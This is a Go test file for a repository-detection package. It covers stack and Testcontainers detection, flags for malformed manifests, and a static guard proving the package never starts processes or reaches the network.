		{"csproj-docker-dotnet", csproj("Docker.DotNet"), true, "App.csproj"},
		{"python-requirements", map[string]string{"requirements.txt": "requests\ntestcontainers[postgres]==4.0\n"}, true, "requirements.txt"},
		{"python-pyproject", map[string]string{"pyproject.toml": "[project]\ndependencies = [\"testcontainers>=4\"]\n"}, true, "pyproject.toml"},
		{"no-trigger-npm", npm("dependencies", `"lodash":"^4"`), false, ""},
		{"no-trigger-npm-lookalike", npm("dependencies", `"my-testcontainers-helper":"^1"`), false, ""},
		{"no-trigger-go", map[string]string{"go.mod": goModLines}, false, ""},
		{"no-trigger-csproj", csproj("Newtonsoft.Json"), false, ""},
		{"no-trigger-python-lookalike", map[string]string{"requirements.txt": "mytestcontainers==1\n"}, false, ""},
	}
	for _, r := range rows {
		t.Run(r.name, func(t *testing.T) {
			root := t.TempDir()
			write(t, root, r.files)
			d := detectWithin(t, root)
			if got := d.DindTrigger(); got != r.want {
				t.Fatalf("DindTrigger() = %v, want %v (signals %+v)", got, r.want, d.Projects)
			}
			if !r.want {
				return
			}
			p := projectAt(t, d, ".")
			found := false
			for _, s := range p.Signals {
				if s.Source == r.source && (s.Value == "testcontainers" || s.Value == "docker-sdk") {
					found = true
				}
			}
			if !found {
				t.Errorf("signals = %+v, want a nested-Docker signal from %s", p.Signals, r.source)
			}
		})
	}
}

// TestDetect_TestcontainersAloneNeverEnablesDind pins the ticket criterion that a
// Testcontainers signal is only a trigger: Detect reports it, and the proposal
// over the same checkout still leaves nested Docker off even where sysbox and
// Docker are both available. The Propose test in config_test.go carries the
// positive control.
func TestDetect_TestcontainersAloneNeverEnablesDind(t *testing.T) {
	fixtures := []struct {
		name  string
		files map[string]string
	}{
		{"root-pnpm", webFiles("")},
		{"apps-web", webFiles("apps/web/")},
		{"go-testcontainers-go", map[string]string{
			"go.mod": goModLines + "\nrequire github.com/testcontainers/testcontainers-go v0.30.0\n",
		}},
	}
	for _, fx := range fixtures {
		t.Run(fx.name, func(t *testing.T) {
			root := t.TempDir()
			write(t, root, fx.files)
			d := detectWithin(t, root)
			if !d.DindTrigger() {
				t.Fatalf("fixture must carry a Testcontainers signal: %+v", d.Projects)
			}
			in := testInputs()
			in.Facts = linuxFacts()

			res := Propose(loadWithin(t, root), d, in)

			if res.Sandbox.DindRequested.Value || res.Sandbox.DindEffective.Value {
				t.Errorf("a trigger alone enabled nested Docker: requested %+v, effective %+v", res.Sandbox.DindRequested, res.Sandbox.DindEffective)
			}
		})
	}
}

func TestDetect_Categories(t *testing.T) {
	t.Run("clean", func(t *testing.T) {
		root := t.TempDir()
		write(t, root, map[string]string{"go.mod": goModLines})
		d := detectWithin(t, root)
		if len(d.Flags) != 0 || d.Monorepo || len(d.Projects) != 1 {
			t.Fatalf("clean Go module: %+v", d)
		}
		p := projectAt(t, d, ".")
		if !hasFinding(p.Stacks, "go", "go.mod") {
			t.Errorf("stacks = %+v", p.Stacks)
		}
		wantFinding(t, "test", p.Test, "go test ./... -coverprofile=coverage.out", "go.mod")
		if got, want := d.Gates(), []string{"go test ./... -coverprofile=coverage.out"}; !reflect.DeepEqual(got, want) {
			t.Errorf("Gates() = %v, want %v", got, want)
		}
	})
	t.Run("legacy", func(t *testing.T) {
		files := map[string]string{
			"package-lock.json": npmLock,
			"package.json":      `{"scripts":{"test":"x"}}`,
		}
		without := t.TempDir()
		write(t, without, files)
		with := t.TempDir()
		write(t, with, files)
		write(t, with, map[string]string{".claude/config.json": `{"sandboxEnabled":true}`})
		if a, b := detectWithin(t, without), detectWithin(t, with); !reflect.DeepEqual(a, b) {
			t.Errorf("a legacy config must not change detection:\nwithout: %+v\nwith:    %+v", a, b)
		}
	})
	t.Run("customized", func(t *testing.T) {
		root := t.TempDir()
		write(t, root, map[string]string{
			"go.mod":   goModLines,
			"Makefile": "build:\n\tgo build ./cmd/...\ntest:\n\tgo test ./...\n",
		})
		d := detectWithin(t, root)
		p := projectAt(t, d, ".")
		wantFinding(t, "build", p.Build, "make build", "Makefile")
		wantFinding(t, "test", p.Test, "make test", "Makefile")
		wantFinding(t, "lint", p.Lint, "golangci-lint run ./...", "go.mod")
		wantFinding(t, "gate", p.Gate, "make test", "Makefile")
		if len(d.Flags) != 0 {
			t.Errorf("flags = %+v", d.Flags)
		}
	})
	t.Run("multi-project", func(t *testing.T) {
		root := t.TempDir()
		files := webFiles("apps/web/")
		files["services/api/go.mod"] = goModLines
		write(t, root, files)
		d := detectWithin(t, root)
		if !d.Monorepo || len(d.Projects) != 2 {
			t.Errorf("multi-project: %+v", d)
		}
	})
	t.Run("ambiguous", func(t *testing.T) {
		root := t.TempDir()
		write(t, root, map[string]string{
			"pnpm-lock.yaml":    pnpmLock,
			"package-lock.json": npmLock,
			"package.json":      webPackageJSON,
		})
		d := detectWithin(t, root)
		if !hasFlag(d.Flags, FlagConflict, ".") {
			t.Errorf("flags = %+v, want a conflict", d.Flags)
		}
		wantNoFinding(t, "test", projectAt(t, d, ".").Test)
	})
	t.Run("unsupported", func(t *testing.T) {
		root := t.TempDir()
		write(t, root, map[string]string{"pom.xml": "<project/>"})
		d := detectWithin(t, root)
		if !hasFlag(d.Flags, FlagUnsupported, "pom.xml") {
			t.Errorf("flags = %+v, want unsupported pom.xml", d.Flags)
		}
		if len(d.Projects) != 0 {
			t.Errorf("an unsupported stack has no commands and no project: %+v", d.Projects)
		}
		if g := d.Gates(); len(g) != 0 {
			t.Errorf("Gates() = %v", g)
		}
	})
	t.Run("malformed", func(t *testing.T) {
		root := t.TempDir()
		write(t, root, map[string]string{
			"package-lock.json": npmLock,
			"package.json":      `{"scripts": {not json`,
		})
		d := detectWithin(t, root)
		if !hasFlag(d.Flags, FlagMalformed, "package.json") {
			t.Errorf("flags = %+v, want malformed package.json", d.Flags)
		}
		if len(d.Projects) != 0 {
			t.Errorf("a malformed manifest yields no signals and no project: %+v", d.Projects)
		}
	})
}

func TestDetect_MalformedShapes(t *testing.T) {
	for name, content := range map[string]string{
		"null":                `null`,
		"array":               `[]`,
		"trailing-data":       `{"name":"x"}{"name":"y"}`,
		"scripts-not-object":  `{"scripts":"build"}`,
		"deps-not-object":     `{"dependencies":[]}`,
		"empty":               ``,
		"truncated-json":      `{"name":`,
		"dev-deps-not-object": `{"devDependencies":"x"}`,
		"script-array":        `{"scripts":{"test":["jest"]}}`,
		"script-empty":        `{"scripts":{"test":""}}`,
		"script-number":       `{"scripts":{"build":1}}`,
		"script-null":         `{"scripts":{"lint":null}}`,
	} {
		t.Run(name, func(t *testing.T) {
			root := t.TempDir()
			write(t, root, map[string]string{"package-lock.json": npmLock, "package.json": content})
			d := detectWithin(t, root)
			if !hasFlag(d.Flags, FlagMalformed, "package.json") {
				t.Errorf("flags = %+v, want malformed package.json", d.Flags)
			}
			if len(d.Projects) != 0 {
				t.Errorf("projects = %+v, want none", d.Projects)
			}
		})
	}
}

func TestDetect_JSONNeverNullSlices(t *testing.T) {
	empty := t.TempDir()
	out := asJSON(t, detectWithin(t, empty))
	for _, want := range []string{`"boundaries":[]`, `"projects":[]`, `"flags":[]`} {
		if !strings.Contains(out, want) {
			t.Errorf("empty detection %s lacks %s", out, want)
		}
	}
	if strings.Contains(out, ":null") {
		t.Errorf("empty detection serialized a null: %s", out)
	}

	clean := t.TempDir()
	write(t, clean, map[string]string{"go.mod": goModLines})
	out = asJSON(t, detectWithin(t, clean))
	if strings.Contains(out, ":null") {
		t.Errorf("clean detection serialized a null: %s", out)
	}
	if !strings.Contains(out, `"signals":[]`) || !strings.Contains(out, `"flags":[]`) {
		t.Errorf("project slices must serialize as empty arrays: %s", out)
	}
}

func TestDetect_GatesNeverNil(t *testing.T) {
	if g := (Detection{}).Gates(); g == nil || len(g) != 0 {
		t.Errorf("Gates() = %#v, want an empty non-nil slice", g)
	}
}

func TestDetect_MissingRootIsAnError(t *testing.T) {
	if _, err := Detect(filepath.Join(t.TempDir(), "absent")); err == nil {
		t.Error("an unopenable checkout root is the one error Detect returns")
	}
}

func TestDetect_NeverExecutes(t *testing.T) {
	root := t.TempDir()
	files := webFiles("")
	delete(files, "package.json")
	files["package.json"] = `{"scripts":{"test":"touch EXECUTED-SCRIPT"}}`
	files["Makefile"] = "build:\n\ttouch EXECUTED-MAKE\n"
	files["go.mod"] = goModLines
	write(t, root, files)

	want := detectWithin(t, root)
	t.Setenv("PATH", "")
	got := detectWithin(t, root)
	if !reflect.DeepEqual(want, got) {
		t.Errorf("detection depends on PATH:\nwith PATH:    %+v\nwithout PATH: %+v", want, got)
	}
	for _, sentinel := range []string{"EXECUTED-SCRIPT", "EXECUTED-MAKE"} {
		if _, err := os.Lstat(filepath.Join(root, sentinel)); err == nil {
			t.Errorf("%s exists: Detect ran repository content", sentinel)
		}
	}
}

// executionViolations walks one parsed file and reports every import or selector
// that could run a process or reach the network. From syscall only O_NONBLOCK is
// allowed (the non-blocking open of a possible FIFO).
func executionViolations(fset *token.FileSet, f *ast.File) []string {
	bannedImports := map[string]bool{"os/exec": true, "net": true, "net/http": true, "plugin": true}
	bannedSelectors := map[string]bool{
		"os.StartProcess": true, "os/exec.Command": true, "os/exec.CommandContext": true,
		"syscall.Exec": true, "syscall.ForkExec": true, "syscall.StartProcess": true,
	}
	var out []string
	local := map[string]string{}
	for _, imp := range f.Imports {
		p, err := strconv.Unquote(imp.Path.Value)
		if err != nil {
			out = append(out, fmt.Sprintf("%s: unreadable import path", fset.Position(imp.Pos())))
			continue
		}
		if bannedImports[p] {
			out = append(out, fmt.Sprintf("%s: imports %s", fset.Position(imp.Pos()), p))
		}
		name := path.Base(p)
		if imp.Name != nil {
			name = imp.Name.Name
		}
		if name == "." {
			out = append(out, fmt.Sprintf("%s: dot import of %s hides selectors", fset.Position(imp.Pos()), p))
		}
		local[name] = p
	}
	ast.Inspect(f, func(n ast.Node) bool {
		sel, ok := n.(*ast.SelectorExpr)
		if !ok {
			return true
		}
		id, ok := sel.X.(*ast.Ident)
		if !ok {
			return true
		}
		pkg, ok := local[id.Name]
		if !ok {
			return true
		}
		qualified := pkg + "." + sel.Sel.Name
		switch {
		case bannedSelectors[qualified]:
			out = append(out, fmt.Sprintf("%s: uses %s", fset.Position(sel.Pos()), qualified))
		case pkg == "syscall" && sel.Sel.Name != "O_NONBLOCK":
			out = append(out, fmt.Sprintf("%s: uses %s (only syscall.O_NONBLOCK is allowed)", fset.Position(sel.Pos()), qualified))
		default:
		}
		return true
	})
	return out
}

func parseSource(t *testing.T, name, src string) (*token.FileSet, *ast.File) {
	t.Helper()
	fset := token.NewFileSet()
	f, err := parser.ParseFile(fset, name, src, 0)
	if err != nil {
		t.Fatalf("parse %s: %v", name, err)
	}
	return fset, f
}

// TestConfigureSourcesDoNotExecute scans every non-test Go file in the package
// at run time, so it also covers files added by later tickets.
func TestConfigureSourcesDoNotExecute(t *testing.T) {
	matches, err := filepath.Glob("*.go")
	if err != nil {
		t.Fatalf("glob: %v", err)
	}
	scanned := map[string]bool{}
	for _, m := range matches {
		if strings.HasSuffix(m, "_test.go") {
			continue
		}
		scanned[m] = true
		src, err := os.ReadFile(m)
		if err != nil {
			t.Fatalf("read %s: %v", m, err)
		}
		fset, f := parseSource(t, m, string(src))
		for _, v := range executionViolations(fset, f) {
			t.Errorf("%s", v)
		}
	}
	if !scanned["detect.go"] {
		t.Fatalf("the guard did not scan detect.go (scanned %v): it would pass vacuously", scanned)
	}
}

// TestConfigureSourcesGuardRejects proves the guard can fail, so it cannot rot
// into always passing.
func TestConfigureSourcesGuardRejects(t *testing.T) {
	bad := map[string]string{
		"os.StartProcess":  "package x\nimport \"os\"\nfunc f() { _, _ = os.StartProcess(\"x\", nil, nil) }\n",
		"os/exec import":   "package x\nimport \"os/exec\"\nvar _ = exec.Command\n",
		"aliased exec":     "package x\nimport run \"os/exec\"\nvar _ = run.CommandContext\n",
		"net import":       "package x\nimport \"net\"\nvar _ net.Conn\n",
		"net/http import":  "package x\nimport \"net/http\"\nvar _ = http.Get\n",
		"plugin import":    "package x\nimport \"plugin\"\nvar _ = plugin.Open\n",
		"syscall.Exec":     "package x\nimport \"syscall\"\nvar _ = syscall.Exec\n",
		"syscall.ForkExec": "package x\nimport \"syscall\"\nvar _ = syscall.ForkExec\n",
		"syscall.Kill":     "package x\nimport \"syscall\"\nvar _ = syscall.Kill\n",
		"dot import":       "package x\nimport . \"syscall\"\nvar _ = O_NONBLOCK\n",
	}
	for name, src := range bad {
		t.Run(name, func(t *testing.T) {
			fset, f := parseSource(t, "synthetic.go", src)
			if len(executionViolations(fset, f)) == 0 {
				t.Errorf("the guard accepted a source that must be rejected:\n%s", src)
			}
		})
	}
	t.Run("O_NONBLOCK is allowed", func(t *testing.T) {
		fset, f := parseSource(t, "synthetic.go", "package x\nimport \"syscall\"\nvar _ = syscall.O_NONBLOCK\n")
		if v := executionViolations(fset, f); len(v) != 0 {
			t.Errorf("syscall.O_NONBLOCK must be allowed: %v", v)
		}
	})
}
